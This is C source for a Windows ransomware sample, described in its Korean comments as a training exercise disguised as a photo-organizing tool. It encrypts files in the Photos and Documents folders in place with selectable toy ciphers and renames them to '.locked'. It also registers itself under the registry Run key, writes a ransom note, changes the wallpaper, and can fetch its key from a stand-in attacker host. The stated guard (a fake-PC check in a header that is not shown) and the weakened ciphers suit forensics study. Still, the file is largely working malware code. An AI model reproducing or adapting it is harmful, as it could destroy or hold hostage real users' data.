// 견본 1: 사진 정리 프로그램인 척하면서 사진을 잠근다. 랜섬웨어의 뼈대만 흉내 낸 연습용이다.
// 가짜 PC 밖에서는 움직이지 않고(guard.h), 암호는 일부러 라운드를 줄인 장난감이다. 퍼지거나 숨는 기능은 없다.
//   -DCIPHER=0..5  섞는 방법   -DKEY=0 난수 · 1 시계 · 2 박힌 값 · 3 서버에서 받은 값(-lwininet)   -DTHREADS 파일마다 스레드를 하나씩 띄워 한꺼번에
//   -DPART  다른 견본(relay.c)이 부품만 가져다 쓴다
//   -DWINDOW  창을 띄우고 단추를 눌러야 시작한다(window.h)
#include "guard.h"
#include <wincrypt.h>
#ifndef CIPHER
#define CIPHER 0
#endif
#ifndef KEY
#define KEY 0
#endif
typedef unsigned int u32;
typedef unsigned char u8;

#if KEY == 2
u8 g_key[32] = {0x5a, 0x65, 0x72, 0x6f, 0x91, 0x3c, 0x48, 0x6f, 0x75, 0x72, 0x17, 0xe2, 0xaa, 0x0d, 0x6b, 0xc4,
                0x39, 0xf1, 0x82, 0x5e, 0x70, 0xbd, 0x26, 0x9a, 0xd3, 0x44, 0x0f, 0xe8, 0x61, 0xb7, 0x1c, 0x95};
#else
u8 g_key[32];
#endif
#ifndef THREADS
static u8 g_buf[4096];
#endif

#if KEY == 3
#include <wininet.h>
#endif
#define ROL(x, n) ((x) << (n) | (x) >> (32 - (n)))

// 열쇠와 원래 내용이 섞이는 곳. 채점에서 정답으로 쓰는 함수다.
__attribute__((noinline)) void mix_bytes(u8 *p, u32 n, u32 at) {
  const u32 *k = (const u32 *)g_key;
#if CIPHER == 0 // 더하고 돌리고 xor 하는 흐름 암호(4라운드로 줄임)
  for (u32 i = 0; i < n; i += 32) {
    u32 s[8];
    for (int j = 0; j < 8; j++) s[j] = k[j];
    s[0] ^= at + i;
    for (int r = 0; r < 4; r++)
      for (int j = 0; j < 8; j++) s[j] += s[(j + 1) & 7], s[(j + 3) & 7] ^= ROL(s[j], 7 + j);
    for (u32 j = 0; j < 32 && i + j < n; j++) p[i + j] ^= ((u8 *)s)[j];
  }
#elif CIPHER == 1 // 열쇠를 되풀이해 xor
  for (u32 i = 0; i < n; i++) p[i] ^= g_key[(at + i) & 31];
#elif CIPHER == 2 // XTEA (8라운드로 줄임)
  for (u32 i = 0; i + 8 <= n; i += 8) {
    u32 a = *(u32 *)(p + i), b = *(u32 *)(p + i + 4), s = 0;
    for (int r = 0; r < 8; r++) {
      a += ((b << 4 ^ b >> 5) + b) ^ (s + k[s & 3]);
      s += 0x9E3779B9;
      b += ((a << 4 ^ a >> 5) + a) ^ (s + k[s >> 11 & 3]);
    }
    *(u32 *)(p + i) = a, *(u32 *)(p + i + 4) = b;
  }
#elif CIPHER == 3 // 열쇠가 표의 칸 번호로만 쓰이는 RC4
  u8 S[256], t;
  for (int i = 0; i < 256; i++) S[i] = i;
  for (int i = 0, j = 0; i < 256; i++) j = (j + S[i] + g_key[i & 31]) & 255, t = S[i], S[i] = S[j], S[j] = t;
  u32 a = at & 255, b = 0;
  for (u32 i = 0; i < n; i++) {
    a = (a + 1) & 255, b = (b + S[a]) & 255, t = S[a], S[a] = S[b], S[b] = t;
    p[i] ^= S[(S[a] + S[b]) & 255];
  }
#elif CIPHER == 4 // 바이트마다 더하기
  for (u32 i = 0; i < n; i++) p[i] = p[i] + g_key[(at + i) % 32] + (u8)i;
#else // 앞 결과가 다음에 이어지는 방식(CBC 꼴)
  u32 v = k[7];
  for (u32 i = 0; i + 4 <= n; i += 4) {
    v = ROL(*(u32 *)(p + i) ^ v, 11) * 0x01000193 + k[i / 4 & 3];
    *(u32 *)(p + i) = v;
  }
#endif
}

__attribute__((noinline)) void make_key(void) {
#if KEY == 0
  HCRYPTPROV h;
  if (CryptAcquireContextW(&h, 0, 0, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT)) CryptGenRandom(h, 32, g_key), CryptReleaseContext(h, 0);
#elif KEY == 1
  u32 s = GetTickCount();
  for (int i = 0; i < 32; i++) s = s * 214013 + 2531011, g_key[i] = s >> 16;
#elif KEY == 3 // 훔친 것을 받는 서버가 열쇠도 내려 주는 방식
  void *i = InternetOpenA("photo/1.0", 0, 0, 0, 0), *u = InternetOpenUrlA(i, "http://key.zero-hour.example/new", 0, 0, 0, 0);
  u8 b[96] = {0};
  DWORD n;
  InternetReadFile(u, b, sizeof b, &n), InternetCloseHandle(u), InternetCloseHandle(i);
  for (int j = 0; j < 96; j++) g_key[j & 31] = g_key[j & 31] * 31 + b[j];
#endif
}

__attribute__((noinline)) void lock_file(const WCHAR *path) {
  HANDLE h = CreateFileW(path, GENERIC_READ | GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
  if (h == INVALID_HANDLE_VALUE) return;
  DWORD n, w;
#ifdef THREADS
  u8 g_buf[4096];
#endif
  for (u32 at = 0; ReadFile(h, g_buf, sizeof g_buf, &n, 0) && n; at += n) {
    mix_bytes(g_buf, n, at);
    SetFilePointer(h, at, 0, FILE_BEGIN);
    WriteFile(h, g_buf, n, &w, 0);
  }
  CloseHandle(h);
  WCHAR to[MAX_PATH];
  lstrcpyW(to, path);
  lstrcatW(to, L".locked");
  MoveFileW(path, to);
}

#ifdef THREADS
static HANDLE g_jobs[64];
static int g_count;
static DWORD WINAPI job(void *path) { lock_file(path); return 0; }
static void lock_soon(const WCHAR *path) {
  WCHAR *p = HeapAlloc(GetProcessHeap(), 0, 2 * MAX_PATH);
  lstrcpyW(p, path);
  if (g_count < 64) g_jobs[g_count++] = CreateThread(0, 0, job, p, 0, 0);
}
#endif

#ifdef WINDOW
static void tell(const WCHAR *name);
#else
#define tell(name)
#endif
__attribute__((noinline)) void lock_folder(const WCHAR *dir) {
  WCHAR path[MAX_PATH];
  WIN32_FIND_DATAW f;
  lstrcpyW(path, dir);
  lstrcatW(path, L"*");
  HANDLE h = FindFirstFileW(path, &f);
  if (h == INVALID_HANDLE_VALUE) return;
  do {
    if (f.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
    lstrcpyW(path, dir);
    lstrcatW(path, f.cFileName);
    tell(f.cFileName);
#ifdef THREADS
    lock_soon(path);
#else
    lock_file(path);
    Sleep(400);
#endif
  } while (FindNextFileW(h, &f));
  FindClose(h);
}

#ifndef PART
static void work(void) {
  make_key();
  // 켤 때마다 다시 실행되게 등록한다. 가짜 레지스트리에만 남는다.
  HKEY k;
  if (!RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, 0, 0, KEY_SET_VALUE, 0, &k, 0)) {
    WCHAR me[MAX_PATH];
    GetModuleFileNameW(0, me, MAX_PATH);
    RegSetValueExW(k, L"PhotoCleaner", 0, REG_SZ, (BYTE *)me, 2 * lstrlenW(me) + 2);
    RegCloseKey(k);
  }
  lock_folder(HOME L"Photos\\");
  lock_folder(HOME L"Documents\\");
#ifdef THREADS
  WaitForMultipleObjects(g_count, g_jobs, TRUE, INFINITE);
#endif
  static const char note[] = "\xef\xbb\xbf당신의 사진과 문서를 잠갔습니다.\r\n(Zero-Hour 연습용 견본입니다. 돈을 요구하지 않습니다.)\r\n";
  HANDLE h = CreateFileW(HOME L"Desktop\\읽어보세요.txt", GENERIC_WRITE, 0, 0, CREATE_ALWAYS, 0, 0);
  DWORD w;
  WriteFile(h, note, sizeof note - 1, &w, 0);
  CloseHandle(h);
  SystemParametersInfoW(SPI_SETDESKWALLPAPER, 0, (void *)(HOME L"locked-wallpaper"), 0);
}

#ifdef WINDOW
#include "window.h"
#else
int WINAPI WinMain(HINSTANCE a, HINSTANCE b, LPSTR c, int d) {
  need_fake_pc();
  Sleep(1500);
  work();
  MessageBoxW(0, L"당신의 사진과 문서를 모두 잠갔습니다.\n\n(연습용 견본입니다. 시간을 되감아 범인을 찾아보세요.)", L"사진 정리 도우미", MB_ICONWARNING);
  return 0;
}
#endif
#endif // PART
